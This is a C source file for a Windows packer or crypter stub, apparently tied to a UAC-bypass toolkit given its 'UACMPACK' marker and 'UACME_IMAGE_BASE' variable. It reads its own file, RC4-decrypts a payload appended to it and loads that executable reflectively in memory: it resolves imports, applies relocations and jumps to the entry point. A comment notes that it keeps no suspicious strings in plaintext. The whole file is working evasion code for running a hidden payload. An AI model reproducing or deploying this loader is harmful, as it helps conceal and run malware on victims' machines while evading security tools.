#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <string.h>

/*
 * Small PE loader: decrypts the appended payload and maps it in memory.
 * No suspicious strings are stored in plaintext.
 */
#define PACK_MAGIC "UACMPACK"
#ifndef IMAGE_REL_BASED_DIR64
#define IMAGE_REL_BASED_DIR64 10
#endif

typedef struct _PACK_FOOTER {
    BYTE Magic[8];
    DWORD PayloadSize;
    BYTE Key[16];
    DWORD Checksum;
} PACK_FOOTER, *PPACK_FOOTER;

typedef void (*PE_ENTRY)(void);

static VOID Rc4Crypt(BYTE *Data, DWORD Length, const BYTE *Key, DWORD KeyLength)
{
    BYTE s[256], t, a, b, k;
    DWORD i, j, n;

    for (i = 0; i < 256; i++) s[i] = (BYTE)i;
    j = 0;
    for (i = 0; i < 256; i++) {
        j = (BYTE)(j + s[i] + Key[i % KeyLength]);
        t = s[i]; s[i] = s[j]; s[j] = t;
    }

    i = 0; j = 0;
    for (n = 0; n < Length; n++) {
        i = (BYTE)(i + 1);
        j = (BYTE)(j + s[i]);
        t = s[i]; s[i] = s[j]; s[j] = t;
        k = s[(BYTE)(s[i] + s[j])];
        Data[n] ^= k;
    }
}

static DWORD ImageChecksum(const BYTE *Data, DWORD Length)
{
    DWORD sum = 0x12345678, i;
    for (i = 0; i < Length; i++) sum = (sum << 1) ^ sum ^ Data[i];
    return sum;
}

static BOOL LoadPayload(BYTE *Payload, DWORD PayloadSize)
{
    BYTE *dos = Payload;
    BYTE *nt, *opt, *sec;
    WORD magic, machine, numSec, optSize;
    DWORD peOff, ep, sizeImage, sizeHeaders, dataDirOff;
    DWORD dirImportRva = 0, dirRelocRva = 0;
    ULONG_PTR imageBase = 0, base, delta;
    DWORD i;

    if (PayloadSize < 0x100) return FALSE;
    if (((PIMAGE_DOS_HEADER)dos)->e_magic != IMAGE_DOS_SIGNATURE) return FALSE;

    peOff = ((PIMAGE_DOS_HEADER)dos)->e_lfanew;
    if (peOff == 0 || peOff + 24 > PayloadSize) return FALSE;
    nt = dos + peOff;
    if (*(DWORD *)nt != IMAGE_NT_SIGNATURE) return FALSE;

    machine = *(WORD *)(nt + 4);
    numSec = *(WORD *)(nt + 6);
    optSize = *(WORD *)(nt + 20);
    opt = nt + 24;

    magic = *(WORD *)opt;
    if (magic == IMAGE_NT_OPTIONAL_HDR32_MAGIC) {
        ep = *(DWORD *)(opt + 16);
        imageBase = *(DWORD *)(opt + 28);
        sizeImage = *(DWORD *)(opt + 56);
        sizeHeaders = *(DWORD *)(opt + 60);
        dataDirOff = 96;
    } else {
        ep = *(DWORD *)(opt + 16);
        imageBase = (ULONG_PTR)(*(ULONGLONG *)(opt + 24));
        sizeImage = *(DWORD *)(opt + 56);
        sizeHeaders = *(DWORD *)(opt + 60);
        dataDirOff = 112;
    }

    if (sizeImage == 0 || sizeImage > 0x10000000) return FALSE;
    if (optSize < dataDirOff + 48) return FALSE;

    dirImportRva = *(DWORD *)(opt + dataDirOff + 8);
    dirRelocRva = *(DWORD *)(opt + dataDirOff + 40);

    base = (ULONG_PTR)VirtualAlloc((LPVOID)imageBase, sizeImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (base == 0)
        base = (ULONG_PTR)VirtualAlloc(NULL, sizeImage,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (base == 0) return FALSE;
    delta = base - imageBase;

    if (sizeHeaders > PayloadSize) sizeHeaders = PayloadSize;
    CopyMemory((PVOID)base, Payload, sizeHeaders);

    sec = nt + 24 + optSize;
    for (i = 0; i < numSec; i++) {
        PIMAGE_SECTION_HEADER sh = (PIMAGE_SECTION_HEADER)(sec + i * 40);
        DWORD rawSize = sh->SizeOfRawData;
        DWORD rawPtr = sh->PointerToRawData;
        if (rawSize == 0 || rawPtr == 0) continue;
        if (rawPtr + rawSize > PayloadSize) rawSize = PayloadSize - rawPtr;
        CopyMemory((PVOID)(base + sh->VirtualAddress), Payload + rawPtr, rawSize);
    }

    /* Resolve imports. */
    if (dirImportRva != 0) {
        PIMAGE_IMPORT_DESCRIPTOR imp = (PIMAGE_IMPORT_DESCRIPTOR)(base + dirImportRva);
        while (imp->Name != 0) {
            HMODULE lib = LoadLibraryA((LPCSTR)(base + imp->Name));
            ULONG_PTR *thunk, *iat;
            if (lib == NULL) return FALSE;
            thunk = (ULONG_PTR *)(base + (imp->OriginalFirstThunk ? imp->OriginalFirstThunk : imp->FirstThunk));
            iat = (ULONG_PTR *)(base + imp->FirstThunk);
            for (; *thunk != 0; thunk++, iat++) {
                ULONG_PTR v = *thunk;
                FARPROC fn;
                if (v & ((ULONG_PTR)1 << (sizeof(ULONG_PTR) * 8 - 1))) {
                    fn = GetProcAddress(lib, (LPCSTR)(ULONG_PTR)(WORD)(v & 0xffff));
                } else {
                    PIMAGE_IMPORT_BY_NAME ib = (PIMAGE_IMPORT_BY_NAME)(base + v);
                    fn = GetProcAddress(lib, (LPCSTR)ib->Name);
                }
                *iat = (ULONG_PTR)fn;
            }
            imp++;
        }
    }

    /* Apply base relocations. */
    if (delta != 0 && dirRelocRva != 0) {
        PIMAGE_BASE_RELOCATION rel = (PIMAGE_BASE_RELOCATION)(base + dirRelocRva);
        while (rel->VirtualAddress != 0 && rel->SizeOfBlock >= 8) {
            DWORD count = (rel->SizeOfBlock - 8) / 2;
            WORD *list = (WORD *)((BYTE *)rel + 8);
            DWORD n;
            for (n = 0; n < count; n++) {
                WORD item = list[n];
                WORD type = (WORD)(item >> 12);
                DWORD off = (DWORD)(item & 0xfff);
                ULONG_PTR *p = (ULONG_PTR *)(base + rel->VirtualAddress + off);
                if (type == IMAGE_REL_BASED_HIGHLOW || type == IMAGE_REL_BASED_DIR64)
                    *p += delta;
            }
            rel = (PIMAGE_BASE_RELOCATION)((BYTE *)rel + rel->SizeOfBlock);
        }
    }

    /* Set final section protections. */
    sec = nt + 24 + optSize;
    for (i = 0; i < numSec; i++) {
        PIMAGE_SECTION_HEADER sh = (PIMAGE_SECTION_HEADER)(sec + i * 40);
        DWORD prot = PAGE_READONLY;
        if (sh->Characteristics & IMAGE_SCN_MEM_EXECUTE) {
            prot = (sh->Characteristics & IMAGE_SCN_MEM_WRITE) ?
                PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
        } else if (sh->Characteristics & IMAGE_SCN_MEM_WRITE) {
            prot = PAGE_READWRITE;
        }
        if (sh->Misc.VirtualSize != 0)
            VirtualProtect((PVOID)(base + sh->VirtualAddress), sh->Misc.VirtualSize, prot, &prot);
    }

    FlushInstructionCache(GetCurrentProcess(), (PVOID)base, sizeImage);

    {
        WCHAR baseStr[32];
        wsprintfW(baseStr, L"%p", (PVOID)base);
        SetEnvironmentVariableW(L"UACME_IMAGE_BASE", baseStr);
    }

    ((PE_ENTRY)(base + ep))();
    return TRUE;
}

int main(void)
{
    WCHAR path[MAX_PATH + 1];
    HANDLE file;
    DWORD size, read = 0;
    BYTE *buf;
    PACK_FOOTER foot;
    DWORD payloadSize;
    BYTE *payload;

    GetModuleFileNameW(NULL, path, MAX_PATH);
    file = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) return 1;

    size = GetFileSize(file, NULL);
    if (size < sizeof(PACK_FOOTER)) { CloseHandle(file); return 1; }

    buf = (BYTE *)VirtualAlloc(NULL, size, MEM_COMMIT, PAGE_READWRITE);
    if (buf == NULL) { CloseHandle(file); return 1; }
    if (!ReadFile(file, buf, size, &read, NULL) || read != size) {
        CloseHandle(file); return 1;
    }
    CloseHandle(file);

    CopyMemory(&foot, buf + size - sizeof(PACK_FOOTER), sizeof(foot));
    if (memcmp(foot.Magic, PACK_MAGIC, 8) != 0) return 1;

    payloadSize = foot.PayloadSize;
    if (payloadSize == 0 || payloadSize > size - sizeof(PACK_FOOTER)) return 1;
    payload = buf + size - sizeof(PACK_FOOTER) - payloadSize;

    if (ImageChecksum(payload, payloadSize) != foot.Checksum) return 1;
    Rc4Crypt(payload, payloadSize, foot.Key, 16);

    LoadPayload(payload, payloadSize);
    return 0;
}
